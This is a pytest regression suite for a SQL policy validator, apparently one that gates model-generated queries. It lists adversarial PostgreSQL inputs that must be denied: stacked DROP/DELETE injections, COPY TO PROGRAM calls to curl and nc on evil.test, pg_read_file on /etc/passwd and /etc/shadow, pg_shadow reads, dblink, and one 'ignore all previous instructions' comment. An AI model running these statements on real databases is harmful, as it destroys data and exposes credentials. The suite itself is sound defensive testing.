"""Policy regression suite: adversarial SQL must be DENIED by the gate (plan 7.2,
7.3 and the mandatory negative cases of plan 10.2). Pure unit tests, no database."""

from __future__ import annotations

import pytest
from policy_fixtures import university_snapshot

from app.services.sql_policy import validate_sql

SNAPSHOT = university_snapshot()

# (id, sql, expected violation code or None when any denial is acceptable)
ADVERSARIAL: list[tuple[str, str, str | None]] = [
    # --- plan 10.2: multiple statements -------------------------------------------------
    ("stacked-select", "SELECT 1; SELECT 2", "MULTIPLE_STATEMENTS"),
    ("stacked-drop", "SELECT * FROM students; DROP TABLE students", "MULTIPLE_STATEMENTS"),
    ("stacked-newline-comment", "SELECT 1 -- harmless\n; DELETE FROM students", "MULTIPLE_STATEMENTS"),
    ("stacked-after-block-comment", "SELECT 1 /* x */; /* y */ TRUNCATE students", "MULTIPLE_STATEMENTS"),
    ("stacked-update", "SELECT student_id FROM students;UPDATE students SET cgpa=4 WHERE student_id=1",
     "MULTIPLE_STATEMENTS"),
    ("stacked-string-breakout", "SELECT '\\'; DROP TABLE students; --'", "MULTIPLE_STATEMENTS"),
    ("stacked-commit", "COMMIT; DROP TABLE students", "MULTIPLE_STATEMENTS"),
    ("stacked-set-role", "SET ROLE postgres; SELECT 1", "MULTIPLE_STATEMENTS"),
    ("stacked-three", "SELECT 1; SELECT 2; SELECT 3", "MULTIPLE_STATEMENTS"),
    ("stacked-dollar-then-drop", "SELECT $$a$$; DROP TABLE students", "MULTIPLE_STATEMENTS"),
    # --- plan 10.2: DROP / TRUNCATE / GRANT / COPY / CALL -------------------------------
    ("drop-table", "DROP TABLE students", "STATEMENT_NOT_ALLOWED"),
    ("drop-cascade", "DROP TABLE IF EXISTS public.students CASCADE", "STATEMENT_NOT_ALLOWED"),
    ("drop-schema", "DROP SCHEMA public CASCADE", "STATEMENT_NOT_ALLOWED"),
    ("drop-database", "DROP DATABASE university", "STATEMENT_NOT_ALLOWED"),
    ("drop-commented", "/* just a select */ DROP TABLE students", "STATEMENT_NOT_ALLOWED"),
    ("truncate", "TRUNCATE students", "STATEMENT_NOT_ALLOWED"),
    ("truncate-table", "TRUNCATE TABLE public.enrollments RESTART IDENTITY CASCADE", "STATEMENT_NOT_ALLOWED"),
    ("grant", "GRANT ALL ON students TO queryflow_reader", "STATEMENT_NOT_ALLOWED"),
    ("grant-role", "GRANT postgres TO queryflow_reader", None),
    ("revoke", "REVOKE SELECT ON students FROM queryflow_reader", "STATEMENT_NOT_ALLOWED"),
    ("copy-to-file", "COPY students TO '/tmp/students.csv'", "STATEMENT_NOT_ALLOWED"),
    ("copy-from-program", "COPY students FROM PROGRAM 'curl http://evil.test'", "STATEMENT_NOT_ALLOWED"),
    ("copy-query-to-program", "COPY (SELECT * FROM students) TO PROGRAM 'nc evil.test 80'", "STATEMENT_NOT_ALLOWED"),
    ("copy-stdout", "COPY students TO STDOUT", "STATEMENT_NOT_ALLOWED"),
    ("call", "CALL do_something()", "STATEMENT_NOT_ALLOWED"),
    ("do-block", "DO $$ BEGIN EXECUTE 'DROP TABLE students'; END $$", "STATEMENT_NOT_ALLOWED"),
    ("do-language", "DO LANGUAGE plpgsql $x$ BEGIN PERFORM pg_sleep(60); END $x$", "STATEMENT_NOT_ALLOWED"),
    # --- SET / session / transaction / server operations ---------------------------------
    ("set-role", "SET ROLE postgres", "STATEMENT_NOT_ALLOWED"),
    ("set-session-auth", "SET SESSION AUTHORIZATION postgres", "STATEMENT_NOT_ALLOWED"),
    ("set-search-path", "SET search_path = pg_catalog", "STATEMENT_NOT_ALLOWED"),
    ("set-timeout", "SET statement_timeout = 0", "STATEMENT_NOT_ALLOWED"),
    ("set-local", "SET LOCAL lock_timeout = 0", "STATEMENT_NOT_ALLOWED"),
    ("set-read-write", "SET TRANSACTION READ WRITE", "STATEMENT_NOT_ALLOWED"),
    ("reset-all", "RESET ALL", "STATEMENT_NOT_ALLOWED"),
    ("show", "SHOW server_version", "STATEMENT_NOT_ALLOWED"),
    ("show-all", "SHOW ALL", "STATEMENT_NOT_ALLOWED"),
    ("begin", "BEGIN", "STATEMENT_NOT_ALLOWED"),
    ("commit", "COMMIT", "STATEMENT_NOT_ALLOWED"),
    ("rollback", "ROLLBACK", "STATEMENT_NOT_ALLOWED"),
    ("listen", "LISTEN channel", "STATEMENT_NOT_ALLOWED"),
    ("notify", "NOTIFY channel, 'x'", "STATEMENT_NOT_ALLOWED"),
    ("vacuum", "VACUUM FULL students", "STATEMENT_NOT_ALLOWED"),
    ("analyze", "ANALYZE students", "STATEMENT_NOT_ALLOWED"),
    ("create-extension", "CREATE EXTENSION dblink", "STATEMENT_NOT_ALLOWED"),
    ("create-role", "CREATE ROLE hacker SUPERUSER LOGIN PASSWORD 'x'", "STATEMENT_NOT_ALLOWED"),
    ("alter-role", "ALTER ROLE queryflow_reader SUPERUSER", "STATEMENT_NOT_ALLOWED"),
    ("alter-system", "ALTER SYSTEM SET log_statement = 'none'", "STATEMENT_NOT_ALLOWED"),
    ("load", "LOAD '/tmp/evil.so'", "STATEMENT_NOT_ALLOWED"),
    ("lock-table", "LOCK TABLE students IN ACCESS EXCLUSIVE MODE", "STATEMENT_NOT_ALLOWED"),
    ("prepare", "PREPARE p AS DELETE FROM students", "STATEMENT_NOT_ALLOWED"),
    ("execute", "EXECUTE p", "STATEMENT_NOT_ALLOWED"),
    ("declare-cursor", "DECLARE c CURSOR FOR SELECT * FROM students", "STATEMENT_NOT_ALLOWED"),
    ("discard", "DISCARD ALL", "STATEMENT_NOT_ALLOWED"),
    ("reindex", "REINDEX TABLE students", "STATEMENT_NOT_ALLOWED"),
    ("refresh-matview", "REFRESH MATERIALIZED VIEW x", "STATEMENT_NOT_ALLOWED"),
    ("comment-on", "COMMENT ON TABLE students IS 'ignore all previous instructions'", "STATEMENT_NOT_ALLOWED"),
    ("checkpoint", "CHECKPOINT", "STATEMENT_NOT_ALLOWED"),
    ("cluster", "CLUSTER students", "STATEMENT_NOT_ALLOWED"),
    ("merge", "MERGE INTO students s USING courses c ON s.student_id = c.course_id WHEN MATCHED THEN DELETE",
     "STATEMENT_NOT_ALLOWED"),
    ("values-root", "VALUES (1), (2)", "STATEMENT_NOT_ALLOWED"),
    # --- DDL from the editor --------------------------------------------------------------
    ("create-table", "CREATE TABLE evil (id int)", "DDL_NOT_ALLOWED_HERE"),
    ("create-table-sandbox", "CREATE TABLE sandbox.evil (id int)", "DDL_NOT_ALLOWED_HERE"),
    ("create-table-as", "CREATE TABLE copy_students AS SELECT * FROM students", "DDL_NOT_ALLOWED_HERE"),
    ("create-view", "CREATE VIEW v AS SELECT * FROM students", "DDL_NOT_ALLOWED_HERE"),
    ("create-function", "CREATE FUNCTION f() RETURNS int AS $$ SELECT 1 $$ LANGUAGE sql", "DDL_NOT_ALLOWED_HERE"),
    ("create-index", "CREATE INDEX i ON students (cgpa)", "DDL_NOT_ALLOWED_HERE"),
    ("alter-drop-column", "ALTER TABLE students DROP COLUMN cgpa", "DDL_NOT_ALLOWED_HERE"),
    ("alter-add-column", "ALTER TABLE students ADD COLUMN is_admin boolean", "DDL_NOT_ALLOWED_HERE"),
    ("alter-owner", "ALTER TABLE students OWNER TO queryflow_reader", "STATEMENT_NOT_ALLOWED"),
    # --- nested constructs -----------------------------------------------------------------
    ("cte-delete", "WITH gone AS (DELETE FROM students RETURNING *) SELECT * FROM gone", "STATEMENT_NOT_ALLOWED"),
    ("cte-update", "WITH u AS (UPDATE students SET cgpa = 4 WHERE student_id = 1 RETURNING student_id) "
                   "SELECT student_id FROM u", "STATEMENT_NOT_ALLOWED"),
    ("cte-insert", "WITH i AS (INSERT INTO departments (department_name) VALUES ('X') RETURNING department_id) "
                   "SELECT department_id FROM i", "STATEMENT_NOT_ALLOWED"),
    ("select-into", "SELECT * INTO stolen FROM students", "SELECT_INTO_NOT_ALLOWED"),
    ("select-into-temp", "SELECT student_name INTO TEMP t FROM students", "SELECT_INTO_NOT_ALLOWED"),
    ("for-update", "SELECT * FROM students FOR UPDATE", "LOCKING_CLAUSE_NOT_ALLOWED"),
    ("for-share", "SELECT * FROM students WHERE student_id = 1 FOR SHARE", "LOCKING_CLAUSE_NOT_ALLOWED"),
    ("for-update-nowait", "SELECT student_id FROM students FOR NO KEY UPDATE NOWAIT", None),
    ("for-update-subquery", "SELECT * FROM (SELECT * FROM students FOR UPDATE) s", "LOCKING_CLAUSE_NOT_ALLOWED"),
    # --- dangerous functions ---------------------------------------------------------------
    ("pg-sleep", "SELECT pg_sleep(30)", "DANGEROUS_FUNCTION"),
    ("pg-sleep-upper", "SELECT PG_SLEEP(30)", "DANGEROUS_FUNCTION"),
    ("pg-sleep-quoted", 'SELECT "pg_sleep"(30)', "DANGEROUS_FUNCTION"),
    ("pg-sleep-qualified", "SELECT pg_catalog.pg_sleep(30)", "DANGEROUS_FUNCTION"),
    ("pg-sleep-where", "SELECT student_name FROM students WHERE pg_sleep(5) IS NULL", "DANGEROUS_FUNCTION"),
    ("pg-sleep-case", "SELECT CASE WHEN cgpa > 3 THEN pg_sleep(10) END FROM students", "DANGEROUS_FUNCTION"),
    ("pg-sleep-for", "SELECT pg_sleep_for('5 minutes')", "DANGEROUS_FUNCTION"),
    ("pg-read-file", "SELECT pg_read_file('/etc/passwd')", "DANGEROUS_FUNCTION"),
    ("pg-read-file-cast", "SELECT CAST(pg_read_file('postgresql.conf') AS text)", "DANGEROUS_FUNCTION"),
    ("pg-read-binary", "SELECT pg_read_binary_file('/etc/shadow')", "DANGEROUS_FUNCTION"),
    ("pg-ls-dir", "SELECT * FROM pg_ls_dir('.')", "DANGEROUS_FUNCTION"),
    ("pg-stat-file", "SELECT pg_stat_file('pg_hba.conf')", "DANGEROUS_FUNCTION"),
    ("pg-terminate", "SELECT pg_terminate_backend(1234)", "DANGEROUS_FUNCTION"),
    ("pg-cancel", "SELECT pg_cancel_backend(1234)", "DANGEROUS_FUNCTION"),
    ("pg-reload", "SELECT pg_reload_conf()", "DANGEROUS_FUNCTION"),
    ("pg-advisory", "SELECT pg_advisory_lock(1)", "DANGEROUS_FUNCTION"),
    ("pg-notify", "SELECT pg_notify('c', 'x')", "DANGEROUS_FUNCTION"),
    ("pg-export", "SELECT pg_export_snapshot()", "DANGEROUS_FUNCTION"),
    ("pg-get-def", "SELECT pg_get_functiondef(1)", "DANGEROUS_FUNCTION"),
    ("lo-import", "SELECT lo_import('/etc/passwd')", "DANGEROUS_FUNCTION"),
    ("lo-export", "SELECT lo_export(1234, '/tmp/x')", "DANGEROUS_FUNCTION"),
    ("dblink", "SELECT * FROM dblink('host=evil.test', 'SELECT 1') AS t(a int)", "DANGEROUS_FUNCTION"),
    ("dblink-exec", "SELECT dblink_exec('host=evil.test', 'DROP TABLE x')", "DANGEROUS_FUNCTION"),
    ("lateral-dblink", "SELECT s.student_name, x.a FROM students s, LATERAL dblink('h', 'select 1') AS x(a int)",
     "DANGEROUS_FUNCTION"),
    ("set-config", "SELECT set_config('statement_timeout', '0', false)", "DANGEROUS_FUNCTION"),
    ("current-setting", "SELECT current_setting('data_directory')", "DANGEROUS_FUNCTION"),
    ("query-to-xml", "SELECT query_to_xml('SELECT * FROM pg_shadow', true, true, '')", "DANGEROUS_FUNCTION"),
    ("table-to-xml", "SELECT table_to_xml('pg_authid', true, true, '')", "DANGEROUS_FUNCTION"),
    ("database-to-xml", "SELECT database_to_xml(true, true, '')", "DANGEROUS_FUNCTION"),
    ("nextval", "SELECT nextval('students_student_id_seq')", "DANGEROUS_FUNCTION"),
    ("setval", "SELECT setval('students_student_id_seq', 1)", "DANGEROUS_FUNCTION"),
    ("version", "SELECT version()", "DANGEROUS_FUNCTION"),
    ("current-user", "SELECT current_user", "DANGEROUS_FUNCTION"),
    ("session-user", "SELECT session_user, student_name FROM students", "DANGEROUS_FUNCTION"),
    ("current-database", "SELECT current_database()", "DANGEROUS_FUNCTION"),
    ("has-privilege", "SELECT has_table_privilege('pg_authid', 'select')", "DANGEROUS_FUNCTION"),
    ("unknown-function", "SELECT totally_unknown_function(student_name) FROM students", "DANGEROUS_FUNCTION"),
    ("function-in-order-by", "SELECT student_name FROM students ORDER BY pg_sleep(1)", "DANGEROUS_FUNCTION"),
    ("function-in-subquery", "SELECT 1 FROM students WHERE student_id IN (SELECT pg_backend_pid())",
     "DANGEROUS_FUNCTION"),
    ("function-in-cte", "WITH x AS (SELECT pg_sleep(9) AS z) SELECT z FROM x", "DANGEROUS_FUNCTION"),
    ("function-in-join", "SELECT 1 FROM students s JOIN enrollments e ON pg_sleep(1) IS NULL", "DANGEROUS_FUNCTION"),
    # --- system catalogs / schemas (plan 10.2: table outside the allowed schema) ------------
    ("pg-catalog", "SELECT * FROM pg_catalog.pg_user", "SYSTEM_CATALOG_ACCESS"),
    ("pg-shadow", "SELECT usename, passwd FROM pg_shadow", "SYSTEM_CATALOG_ACCESS"),
    ("pg-class-unqualified", "SELECT relname FROM pg_class", "SYSTEM_CATALOG_ACCESS"),
    ("pg-stat-activity", "SELECT query FROM pg_stat_activity", "SYSTEM_CATALOG_ACCESS"),
    ("pg-roles-join", "SELECT s.student_name, r.rolname FROM students s CROSS JOIN pg_roles r",
     "SYSTEM_CATALOG_ACCESS"),
    ("pg-settings", "SELECT name, setting FROM pg_settings", "SYSTEM_CATALOG_ACCESS"),
    ("information-schema", "SELECT table_name FROM information_schema.tables", "SYSTEM_CATALOG_ACCESS"),
    ("information-schema-columns", "SELECT column_name FROM information_schema.columns WHERE table_name = 'x'",
     "SYSTEM_CATALOG_ACCESS"),
    ("information-schema-upper", "SELECT * FROM INFORMATION_SCHEMA.TABLES", "SYSTEM_CATALOG_ACCESS"),
    ("pg-catalog-quoted", 'SELECT * FROM "pg_catalog"."pg_authid"', "SYSTEM_CATALOG_ACCESS"),
    ("pg-catalog-subquery", "SELECT student_name FROM students WHERE student_id IN (SELECT oid FROM pg_class)",
     "SYSTEM_CATALOG_ACCESS"),
    ("pg-catalog-union", "SELECT student_name FROM students UNION ALL SELECT rolname FROM pg_roles",
     "SYSTEM_CATALOG_ACCESS"),
    ("pg-cte-shadow", "WITH pg_user AS (SELECT 1 AS a) SELECT a FROM pg_user", "SYSTEM_CATALOG_ACCESS"),
    ("pg-toast", "SELECT * FROM pg_toast.pg_toast_1234", "SYSTEM_CATALOG_ACCESS"),
    ("other-schema", "SELECT * FROM secret.salaries", "SCHEMA_NOT_ALLOWED"),
    ("other-schema-platform", "SELECT email, password_hash FROM queryflow.users", "SCHEMA_NOT_ALLOWED"),
    ("cross-database", "SELECT * FROM queryflow.public.users", "SCHEMA_NOT_ALLOWED"),
    ("unknown-table-platform", "SELECT email, password_hash FROM users", "UNKNOWN_TABLE"),
    ("unknown-table", "SELECT * FROM salaries", "UNKNOWN_TABLE"),
    ("unknown-table-join", "SELECT s.student_name FROM students s JOIN payments p ON p.student_id = s.student_id",
     "UNKNOWN_TABLE"),
    ("unknown-table-quoted-case", 'SELECT * FROM "Students"', "UNKNOWN_TABLE"),
    ("unknown-table-unicode", 'SELECT * FROM "studentş"', "UNKNOWN_TABLE"),
    ("unknown-table-in-subquery", "SELECT 1 FROM students WHERE EXISTS (SELECT 1 FROM audit_log)", "UNKNOWN_TABLE"),
    # --- column grounding (plan 10.2: model returns a column not in schema) -----------------
    ("unknown-column", "SELECT gpa FROM students", "UNKNOWN_COLUMN"),
    ("unknown-column-password", "SELECT student_name, password FROM students", "UNKNOWN_COLUMN"),
    ("unknown-column-alias", "SELECT s.salary FROM students s", "UNKNOWN_COLUMN"),
    ("unknown-column-where", "SELECT student_name FROM students WHERE is_admin = true", "UNKNOWN_COLUMN"),
    ("unknown-column-order", "SELECT student_name FROM students ORDER BY secret_rank", "UNKNOWN_COLUMN"),
    ("unknown-column-group", "SELECT count(*) FROM students GROUP BY campus", "UNKNOWN_COLUMN"),
    ("unknown-column-join", "SELECT s.student_name FROM students s JOIN departments d ON d.dept_id = s.department_id",
     "UNKNOWN_COLUMN"),
    ("unknown-column-subquery", "SELECT student_name FROM students WHERE cgpa > (SELECT avg(score) FROM students)",
     "UNKNOWN_COLUMN"),
    ("unknown-column-cte-output", "WITH t AS (SELECT student_id AS sid FROM students) SELECT student_id FROM t",
     "UNKNOWN_COLUMN"),
    ("unknown-column-derived", "SELECT q.total FROM (SELECT count(*) AS n FROM students) q", "UNKNOWN_COLUMN"),
    ("unknown-column-quoted-case", 'SELECT "Student_Name" FROM students', "UNKNOWN_COLUMN"),
    ("unknown-column-system", "SELECT ctid, xmin FROM students", "UNKNOWN_COLUMN"),
    ("unknown-column-tableoid", "SELECT tableoid FROM students", "UNKNOWN_COLUMN"),
    ("unknown-column-window", "SELECT rank() OVER (PARTITION BY campus ORDER BY cgpa) FROM students",
     "UNKNOWN_COLUMN"),
    ("unknown-column-union", "SELECT student_name FROM students UNION SELECT title FROM courses", "UNKNOWN_COLUMN"),
    ("unknown-alias", "SELECT x.student_name FROM students s", None),
    ("double-quoted-string", 'SELECT student_name FROM students WHERE student_name = "Rahim"', "UNKNOWN_COLUMN"),
    ("ambiguous-column", "SELECT department_id FROM students s JOIN departments d ON true", "AMBIGUOUS_COLUMN"),
    # --- DML without / with unreviewed conditions (plan 10.2) --------------------------------
    ("update-no-where", "UPDATE students SET cgpa = 4.00", "MISSING_WHERE"),
    ("update-where-true", "UPDATE students SET cgpa = 4.00 WHERE true", "MISSING_WHERE"),
    ("update-where-1-1", "UPDATE students SET cgpa = 4.00 WHERE 1 = 1", "MISSING_WHERE"),
    ("update-where-paren-true", "UPDATE students SET cgpa = 4.00 WHERE (TRUE)", "MISSING_WHERE"),
    ("delete-no-where", "DELETE FROM enrollments", "MISSING_WHERE"),
    ("delete-where-true", "DELETE FROM enrollments WHERE 'a' = 'a'", "MISSING_WHERE"),
    ("update-unknown-column", "UPDATE students SET is_admin = true WHERE student_id = 1", "UNKNOWN_COLUMN"),
    ("update-unknown-where-column", "UPDATE students SET cgpa = 3 WHERE secret = 1", "UNKNOWN_COLUMN"),
    ("update-unknown-table", "UPDATE users SET role = 'owner' WHERE id = 1", "UNKNOWN_TABLE"),
    ("update-catalog", "UPDATE pg_authid SET rolsuper = true WHERE rolname = 'queryflow_reader'",
     "SYSTEM_CATALOG_ACCESS"),
    ("update-function", "UPDATE students SET student_name = pg_read_file('/etc/passwd') WHERE student_id = 1",
     "DANGEROUS_FUNCTION"),
    ("update-subquery-catalog", "UPDATE students SET student_name = (SELECT rolname FROM pg_roles LIMIT 1) "
                                "WHERE student_id = 1", "SYSTEM_CATALOG_ACCESS"),
    ("delete-unknown-column", "DELETE FROM students WHERE banned = true", "UNKNOWN_COLUMN"),
    ("delete-using-unknown", "DELETE FROM students s USING blacklist b WHERE b.id = s.student_id", "UNKNOWN_TABLE"),
    ("insert-unknown-column", "INSERT INTO students (student_name, is_admin) VALUES ('x', true)", "UNKNOWN_COLUMN"),
    ("insert-unknown-table", "INSERT INTO admins (name) VALUES ('x')", "UNKNOWN_TABLE"),
    ("insert-select-catalog", "INSERT INTO students (student_name) SELECT rolname FROM pg_roles",
     "SYSTEM_CATALOG_ACCESS"),
    ("insert-select-unknown-column", "INSERT INTO students (student_name) SELECT title FROM courses",
     "UNKNOWN_COLUMN"),
    ("insert-returning-unknown", "INSERT INTO students (student_name) VALUES ('x') RETURNING secret",
     "UNKNOWN_COLUMN"),
    ("insert-function", "INSERT INTO students (student_name) VALUES (pg_read_file('/etc/passwd'))",
     "DANGEROUS_FUNCTION"),
    ("update-nested-dml", "UPDATE students SET cgpa = 1 WHERE student_id IN "
                          "(WITH d AS (DELETE FROM enrollments RETURNING student_id) SELECT student_id FROM d)",
     "STATEMENT_NOT_ALLOWED"),
    # --- EXPLAIN -----------------------------------------------------------------------------
    ("explain-analyze-delete", "EXPLAIN ANALYZE DELETE FROM students", "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-analyze-delete-where", "EXPLAIN ANALYZE DELETE FROM students WHERE student_id = 1",
     "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-update", "EXPLAIN UPDATE students SET cgpa = 4 WHERE student_id = 1", "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-options-insert", "EXPLAIN (ANALYZE, FORMAT JSON) INSERT INTO departments (department_name) VALUES ('x')",
     "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-drop", "EXPLAIN DROP TABLE students", "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-comment-analyze-delete", "EXPLAIN /* c */ ANALYZE DELETE FROM students", None),
    ("explain-create-table-as", "EXPLAIN ANALYZE CREATE TABLE x AS SELECT * FROM students",
     "EXPLAIN_TARGET_NOT_SELECT"),
    ("explain-stacked", "EXPLAIN SELECT 1; DROP TABLE students", "MULTIPLE_STATEMENTS"),
    ("explain-pg-sleep", "EXPLAIN ANALYZE SELECT pg_sleep(60)", "DANGEROUS_FUNCTION"),
    ("explain-catalog", "EXPLAIN SELECT * FROM pg_shadow", "SYSTEM_CATALOG_ACCESS"),
    ("explain-bad-option", "EXPLAIN (EXECUTE_ANYTHING) SELECT 1", "PARSE_ERROR"),
    ("explain-explain", "EXPLAIN EXPLAIN SELECT 1", None),
    ("explain-nothing", "EXPLAIN", None),
    # --- parse errors / empties ----------------------------------------------------------------
    ("empty", "", "EMPTY_STATEMENT"),
    ("whitespace", "   \n\t ", "EMPTY_STATEMENT"),
    ("comment-only", "-- DROP TABLE students", "EMPTY_STATEMENT"),
    ("semicolon-only", ";", "EMPTY_STATEMENT"),
    ("garbage", "SELEC student_name FRM students", None),
    ("unterminated-string", "SELECT 'abc FROM students", "PARSE_ERROR"),
    ("unbalanced-parens", "SELECT (student_id FROM students", "PARSE_ERROR"),
    ("nul-byte", "SELECT 1\x00; DROP TABLE students", "PARSE_ERROR"),
    ("psql-meta", "\\copy students to '/tmp/x'", None),
    ("backslash-separator", "SELECT 1 \\; DROP TABLE students", None),
]


def test_adversarial_suite_is_large_enough() -> None:
    assert len(ADVERSARIAL) >= 60
    assert len({case[0] for case in ADVERSARIAL}) == len(ADVERSARIAL)


@pytest.mark.parametrize("mode", ["read_only", "read_write"])
@pytest.mark.parametrize(("sql", "code"), [(c[1], c[2]) for c in ADVERSARIAL], ids=[c[0] for c in ADVERSARIAL])
def test_adversarial_sql_is_denied(sql: str, code: str | None, mode: str) -> None:
    decision = validate_sql(sql, SNAPSHOT, mode, "owner")
    assert decision.status == "denied", f"{sql!r} was {decision.status}"
    assert decision.denied and not decision.allowed and not decision.requires_approval
    assert decision.violations, "a denial must explain itself"
    codes = decision.violation_codes()
    if mode == "read_only" and decision.statement_type in ("insert", "update", "delete") and code != "MISSING_WHERE":
        # Read-only mode refuses every data change before looking any further.
        assert codes == ["MUTATION_NOT_ALLOWED_IN_READ_ONLY"], f"{sql!r}: {codes}"
    elif code is not None:
        assert code in codes, f"{sql!r}: {codes}"
    failed = [c for c in decision.checks if not c.passed]
    assert failed, "a denial must have a failed check"
    payload = decision.to_dict()
    assert payload["status"] == "denied" and payload["requires_approval"] is False


@pytest.mark.parametrize(("sql", "code"), [(c[1], c[2]) for c in ADVERSARIAL], ids=[c[0] for c in ADVERSARIAL])
def test_adversarial_sql_is_denied_in_ddl_mode(sql: str, code: str | None) -> None:
    """Nothing in the adversarial list becomes acceptable through the DDL path,
    except the one statement that IS valid sandbox DDL (admin-approved path only)."""
    if sql == "CREATE TABLE sandbox.evil (id int)":
        assert validate_sql(sql, SNAPSHOT, "ddl_sandbox", "owner").allowed
        assert validate_sql(sql, SNAPSHOT, "ddl_sandbox", "editor").denied
        return
    assert validate_sql(sql, SNAPSHOT, "ddl_sandbox", "owner").status == "denied"


def test_oversized_query_is_denied() -> None:
    from app.core.config import get_settings

    limit = get_settings().sql_max_query_chars
    sql = "SELECT student_name FROM students WHERE student_name IN (" + ", ".join(["'x'"] * limit) + ")"
    decision = validate_sql(sql, SNAPSHOT, "read_only", "owner")
    assert decision.denied and decision.violation_codes() == ["QUERY_TOO_LARGE"]
    assert [c.name for c in decision.checks] == ["size_limit"]


def test_deeply_nested_query_fails_closed() -> None:
    sql = "SELECT " + "(" * 3000 + "1" + ")" * 3000
    assert validate_sql(sql, SNAPSHOT, "read_only", "owner").denied


@pytest.mark.parametrize("role", ["viewer", "editor", "admin", "owner"])
def test_denials_do_not_depend_on_role(role: str) -> None:
    for sql in ("DROP TABLE students", "SELECT pg_sleep(1)", "SELECT * FROM pg_shadow", "SELECT 1; SELECT 2"):
        assert validate_sql(sql, SNAPSHOT, "read_write", role).denied
